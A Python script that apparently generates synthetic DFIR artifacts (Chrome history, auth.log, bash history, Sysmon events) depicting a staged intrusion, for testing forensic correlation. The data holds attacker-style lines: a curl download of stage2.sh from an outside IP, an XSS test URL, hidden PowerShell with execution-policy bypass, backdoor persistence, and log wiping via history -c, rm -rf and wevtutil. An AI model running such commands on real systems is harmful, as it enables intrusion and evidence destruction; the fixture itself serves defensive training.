"""Deterministic synthetic multi-source DFIR incident artifact generator."""

from __future__ import annotations

import json
import os
import sqlite3
from datetime import datetime, timedelta, timezone
from pathlib import Path

BASE_DT = datetime(2026, 12, 10, 14, 0, 0, tzinfo=timezone.utc)
WEBKIT_EPOCH = datetime(1601, 1, 1, tzinfo=timezone.utc)


def _ts(minutes: int = 0, seconds: int = 0) -> datetime:
    return BASE_DT + timedelta(minutes=minutes, seconds=seconds)


def _to_webkit(dt: datetime) -> int:
    return int((dt - WEBKIT_EPOCH).total_seconds() * 1_000_000)


def _to_unix(dt: datetime) -> int:
    return int(dt.timestamp())


def _to_syslog(dt: datetime) -> str:
    return dt.strftime("%b %d %H:%M:%S")


def _to_iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def generate_chrome_history(dest: Path) -> None:
    if dest.exists():
        dest.unlink()
    conn = sqlite3.connect(str(dest))
    try:
        conn.executescript(
            """
            CREATE TABLE meta (key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR);
            CREATE TABLE urls (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                url LONGVARCHAR,
                title LONGVARCHAR,
                visit_count INTEGER DEFAULT 0 NOT NULL,
                typed_count INTEGER DEFAULT 0 NOT NULL,
                last_visit_time INTEGER NOT NULL,
                hidden INTEGER DEFAULT 0 NOT NULL
            );
            CREATE TABLE visits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                url INTEGER NOT NULL,
                visit_time INTEGER NOT NULL,
                from_visit INTEGER,
                transition INTEGER DEFAULT 0 NOT NULL,
                segment_id INTEGER,
                visit_duration INTEGER DEFAULT 0 NOT NULL
            );
            CREATE TABLE downloads (
                id INTEGER PRIMARY KEY,
                guid VARCHAR NOT NULL,
                current_path LONGVARCHAR NOT NULL,
                target_path LONGVARCHAR NOT NULL,
                start_time INTEGER NOT NULL,
                received_bytes INTEGER NOT NULL,
                total_bytes INTEGER NOT NULL,
                state INTEGER NOT NULL,
                danger_type INTEGER NOT NULL,
                interrupt_reason INTEGER NOT NULL,
                end_time INTEGER NOT NULL,
                opened INTEGER NOT NULL,
                referrer VARCHAR NOT NULL,
                site_url VARCHAR NOT NULL,
                tab_url VARCHAR NOT NULL,
                mime_type VARCHAR NOT NULL
            );
            CREATE TABLE downloads_url_chains (
                id INTEGER NOT NULL,
                chain_index INTEGER NOT NULL,
                url LONGVARCHAR NOT NULL,
                PRIMARY KEY (id, chain_index)
            );
            """
        )
        conn.execute("INSERT INTO meta VALUES ('version', '128')")

        url_entries = [
            (1, "https://docs.python.org/3/library/sqlite3.html", "sqlite3 — DB-API 2.0 interface", _ts(1, 12)),
            (2, "https://github.com/explore", "Explore GitHub", _ts(3, 40)),
            (3, "https://stackoverflow.com/questions/4719438", "Python SQLite read-only mode", _ts(6, 15)),
            (4, "https://learn.microsoft.com/en-us/sysinternals/", "Sysinternals Suite Docs", _ts(14, 5)),
            (5, "http://localhost:3000/dashboard", "Internal Dev Dashboard", _ts(16, 22)),
            (6, "http://attacker.test/?q=<script>alert(1)</script>", "Search Portal XSS Test", _ts(19, 45)),
            (7, "http://cdn-update-portal.test/security/notice", "Urgent Security Update Portal", _ts(21, 30)),
            (8, "http://cdn-update-portal.test/billing/invoice_viewer", "Billing Portal", _ts(39, 12)),
            (9, "https://docs.python.org/3/using/windows.html", "Using Python on Windows", _ts(72, 10)),
            (10, "https://support.google.com/chrome/answer/95414", "Chrome Update Help", _ts(95, 5)),
        ]

        for uid, url, title, dt in url_entries:
            wk = _to_webkit(dt)
            conn.execute(
                "INSERT INTO urls (id, url, title, visit_count, typed_count, last_visit_time, hidden) VALUES (?, ?, ?, 1, 0, ?, 0)",
                (uid, url, title, wk),
            )
            conn.execute(
                "INSERT INTO visits (url, visit_time, from_visit, transition, visit_duration) VALUES (?, ?, 0, 805306368, 4500000)",
                (uid, wk),
            )

        downloads = [
            (
                1,
                "guid-dl-001",
                "/home/jdoe/Downloads/update_patch.sh.crdownload",
                "/home/jdoe/Downloads/update_patch.sh",
                _ts(22, 10),
                4096,
                "http://cdn-update-portal.test/security/notice",
                "http://cdn-update-portal.test/files/update_patch.sh",
                "text/x-shellscript",
            ),
            (
                2,
                "guid-dl-002",
                "C:\\Users\\jdoe\\Downloads\\invoice_viewer.ps1.crdownload",
                "C:\\Users\\jdoe\\Downloads\\invoice_viewer.ps1",
                _ts(40, 5),
                12288,
                "http://cdn-update-portal.test/billing/invoice_viewer",
                "http://cdn-update-portal.test/files/invoice_viewer.ps1",
                "application/octet-stream",
            ),
            (
                3,
                "guid-dl-003",
                "/home/jdoe/Downloads/python-docs.pdf",
                "/home/jdoe/Downloads/python-docs.pdf",
                _ts(73, 0),
                2048000,
                "https://docs.python.org/3/",
                "https://docs.python.org/3/archives/python-3.13-docs.pdf",
                "application/pdf",
            ),
        ]
        for did, guid, cur_p, tgt_p, dt, sz, ref, src_url, mime in downloads:
            wk_start = _to_webkit(dt)
            wk_end = _to_webkit(dt + timedelta(seconds=2))
            conn.execute(
                """
                INSERT INTO downloads VALUES (
                    ?, ?, ?, ?, ?, ?, ?, 1, 0, 0, ?, 0, ?, ?, ?, ?
                )
                """,
                (did, guid, cur_p, tgt_p, wk_start, sz, sz, wk_end, ref, src_url, ref, mime),
            )
            conn.execute(
                "INSERT INTO downloads_url_chains VALUES (?, 0, ?)",
                (did, src_url),
            )

        conn.commit()
    finally:
        conn.close()


def generate_auth_log(dest: Path) -> None:
    lines: list[str] = []

    def add(dt: datetime, proc: str, msg: str) -> None:
        lines.append(f"{_to_syslog(dt)} prod-web-01 {proc}: {msg}")

    # Routine keepalive noise
    for minute in (0, 5, 15, 30, 45, 60, 75, 90, 105, 120):
        add(_ts(minute, 1), "CRON[1102]", "(root) CMD (   cd / && run-parts --report /etc/cron.hourly)")
        add(_ts(minute, 2), "CRON[1102]", "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
        add(_ts(minute, 3), "CRON[1102]", "pam_unix(cron:session): session closed for user root")
        add(_ts(minute, 10), "systemd[1]", "Started Session 42 of User jdoe.")

    # SSH Brute-force burst (CORR-002 Step 1: 7 failures from 185.220.101.42)
    brute_targets = [
        (_ts(8, 5), "root", 49110, True),
        (_ts(8, 22), "admin", 49118, True),
        (_ts(8, 49), "ubuntu", 49129, True),
        (_ts(9, 14), "jdoe", 49144, False),
        (_ts(9, 41), "jdoe", 49160, False),
        (_ts(10, 19), "jdoe", 49183, False),
        (_ts(11, 18), "jdoe", 49201, False),
    ]
    for dt, user, port, invalid in brute_targets:
        prefix = "invalid user " if invalid else ""
        add(
            dt,
            "sshd[2410]",
            f"Failed password for {prefix}{user} from 185.220.101.42 port {port} ssh2",
        )

    # Successful login following brute force (CORR-002 Step 2)
    add(
        _ts(12, 4),
        "sshd[2455]",
        "Accepted password for jdoe from 185.220.101.42 port 51822 ssh2",
    )
    add(
        _ts(12, 5),
        "sshd[2455]",
        "pam_unix(sshd:session): session opened for user jdoe(uid=1000) by (uid=0)",
    )

    # Post-execution privilege escalation & persistence (CORR-003 Step 2)
    add(
        _ts(25, 30),
        "sudo",
        "    jdoe : TTY=pts/1 ; PWD=/home/jdoe ; USER=root ; COMMAND=/usr/bin/systemctl enable --now backdoor.service",
    )
    add(
        _ts(26, 12),
        "useradd[3841]",
        "new user: name=svc_backup, UID=1009, GID=1009, home=/home/svc_backup, shell=/bin/bash",
    )

    # Additional routine noise later in session
    add(_ts(110, 40), "systemd-logind[812]", "New session 58 of user jdoe.")
    add(_ts(125, 0), "CRON[4120]", "(root) CMD (/usr/lib/sysstat/sa1 1 1)")

    dest.write_text("\n".join(lines) + "\n", encoding="utf-8")


def generate_bash_history(dest: Path) -> None:
    entries = [
        # Routine noise
        (_ts(2, 0), "ls -la"),
        (_ts(2, 18), "cd /home/jdoe"),
        (_ts(2, 35), "pwd"),
        (_ts(4, 10), "git status"),
        (_ts(5, 0), "cat README.md"),
        (_ts(7, 5), "clear"),
        # Recon + Staging (CORR-004)
        (_ts(17, 30), "whoami"),
        (_ts(17, 42), "id"),
        (_ts(17, 55), "uname -a"),
        (_ts(18, 12), "ip a"),
        (_ts(18, 35), "cat /etc/passwd"),
        (_ts(19, 20), "curl -fsSL http://185.220.101.42:8080/stage2.sh -o /tmp/stage2.sh"),
        # Payload execution matching Chrome download (CORR-001)
        (_ts(24, 15), "chmod +x /home/jdoe/Downloads/update_patch.sh && /home/jdoe/Downloads/update_patch.sh"),
        # Routine noise mixed in
        (_ts(32, 0), "ls -lh /tmp"),
        (_ts(48, 0), "pwd"),
        (_ts(55, 10), "clear"),
        # Anti-forensics / log tampering (CORR-005)
        (_ts(62, 10), "history -c"),
        (_ts(62, 25), "unset HISTFILE"),
        (_ts(62, 50), "rm -rf /var/log/auth.log.1"),
        # Later routine noise
        (_ts(98, 15), "ls -la"),
        (_ts(104, 30), "exit"),
    ]
    lines: list[str] = []
    for dt, cmd in entries:
        lines.append(f"#{_to_unix(dt)}")
        lines.append(cmd)
    dest.write_text("\n".join(lines) + "\n", encoding="utf-8")


def generate_sysmon_jsonl(dest: Path) -> None:
    events = [
        # Routine Windows noise
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(5, 12)),
            "User": "NT AUTHORITY\\SYSTEM",
            "Image": "C:\\Windows\\System32\\SearchIndexer.exe",
            "CommandLine": "C:\\Windows\\System32\\SearchIndexer.exe /Embedding",
            "ProcessId": 1924,
        },
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(11, 0)),
            "User": "NT AUTHORITY\\LOCAL SERVICE",
            "Image": "C:\\Windows\\System32\\svchost.exe",
            "CommandLine": "C:\\Windows\\System32\\svchost.exe -k LocalService -p",
            "ProcessId": 1088,
        },
        {
            "EventID": 3,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(16, 45)),
            "User": "NT AUTHORITY\\SYSTEM",
            "Image": "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe",
            "DestinationIp": "13.107.42.14",
            "DestinationPort": 443,
            "DestinationHostname": "msedge.api.cdp.microsoft.com",
        },
        # Windows Logon events
        {
            "EventID": 4625,
            "Channel": "Security",
            "Computer": "WS-FINANCE-04.corp.local",
            "SystemTime": _to_iso(_ts(35, 10)),
            "TargetUserName": "jdoe",
            "IpAddress": "185.220.101.42",
            "LogonType": 10,
        },
        {
            "EventID": 4624,
            "Channel": "Security",
            "Computer": "WS-FINANCE-04.corp.local",
            "SystemTime": _to_iso(_ts(36, 5)),
            "TargetUserName": "jdoe",
            "IpAddress": "10.20.4.18",
            "LogonType": 2,
        },
        # Windows Recon (CORR-004 Step 1)
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(38, 40)),
            "User": "CORP\\jdoe",
            "Image": "C:\\Windows\\System32\\whoami.exe",
            "CommandLine": "whoami.exe /all",
            "ProcessId": 6412,
        },
        # Suspicious PowerShell execution of downloaded invoice_viewer.ps1 (CORR-001 Step 2 + CORR-003 Step 1)
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(42, 10)),
            "User": "CORP\\jdoe",
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -File C:\\Users\\jdoe\\Downloads\\invoice_viewer.ps1",
            "ParentImage": "C:\\Windows\\explorer.exe",
            "ProcessId": 7204,
        },
        # Outbound C2 Network Connect (CORR-004 Step 2)
        {
            "EventID": 3,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(43, 5)),
            "User": "CORP\\jdoe",
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "DestinationIp": "185.220.101.42",
            "DestinationPort": 443,
            "DestinationHostname": "cdn-update-portal.test",
            "ProcessId": 7204,
        },
        # Sysmon File Create drop
        {
            "EventID": 11,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(44, 12)),
            "User": "CORP\\jdoe",
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "TargetFilename": "C:\\ProgramData\\WindowsTelemetry\\svchost_upd.exe",
            "ProcessId": 7204,
        },
        # Persistence service installation 7045 (CORR-003 Step 2)
        {
            "EventID": 7045,
            "Channel": "System",
            "Computer": "WS-FINANCE-04.corp.local",
            "SystemTime": _to_iso(_ts(46, 30)),
            "User": "NT AUTHORITY\\SYSTEM",
            "ServiceName": "WinTelemetrySvc",
            "ImagePath": "C:\\ProgramData\\WindowsTelemetry\\svchost_upd.exe",
            "ServiceType": "user mode service",
            "StartType": "auto start",
        },
        # Windows Defender routine background scan noise
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(70, 0)),
            "User": "NT AUTHORITY\\SYSTEM",
            "Image": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MpCmdRun.exe",
            "CommandLine": "MpCmdRun.exe -IdleTask -TaskName WdCacheMaintenance",
            "ProcessId": 3104,
        },
        # Event log clearing attempt 4688 (CORR-005)
        {
            "EventID": 4688,
            "Channel": "Security",
            "Computer": "WS-FINANCE-04.corp.local",
            "SystemTime": _to_iso(_ts(78, 15)),
            "SubjectUserName": "jdoe",
            "NewProcessName": "C:\\Windows\\System32\\wevtutil.exe",
            "CommandLine": "wevtutil.exe cl Security",
            "ProcessId": 8820,
        },
        # Routine background noise
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-FINANCE-04.corp.local",
            "UtcTime": _to_iso(_ts(115, 20)),
            "User": "CORP\\jdoe",
            "Image": "C:\\Windows\\System32\\RuntimeBroker.exe",
            "CommandLine": "C:\\Windows\\System32\\RuntimeBroker.exe -Embedding",
            "ProcessId": 5028,
        },
    ]

    with open(dest, "w", encoding="utf-8") as fh:
        for ev in events:
            fh.write(json.dumps(ev) + "\n")


def generate_incident_dataset(output_dir: str | Path) -> list[Path]:
    """Generate the complete multi-source incident_01 dataset deterministically."""
    out = Path(output_dir)
    out.mkdir(parents=True, exist_ok=True)

    chrome_path = out / "chrome_history.sqlite"
    auth_path = out / "auth.log"
    bash_path = out / ".bash_history"
    sysmon_path = out / "sysmon_events.jsonl"

    generate_chrome_history(chrome_path)
    generate_auth_log(auth_path)
    generate_bash_history(bash_path)
    generate_sysmon_jsonl(sysmon_path)

    fixed_mtime = _ts(150, 0).timestamp()
    files = [chrome_path, auth_path, bash_path, sysmon_path]
    for fpath in files:
        os.utime(fpath, (fixed_mtime, fixed_mtime))
    return files


if __name__ == "__main__":
    default_dir = Path(__file__).resolve().parent / "incident_01"
    generated = generate_incident_dataset(default_dir)
    for item in generated:
        print(f"Generated {item}")
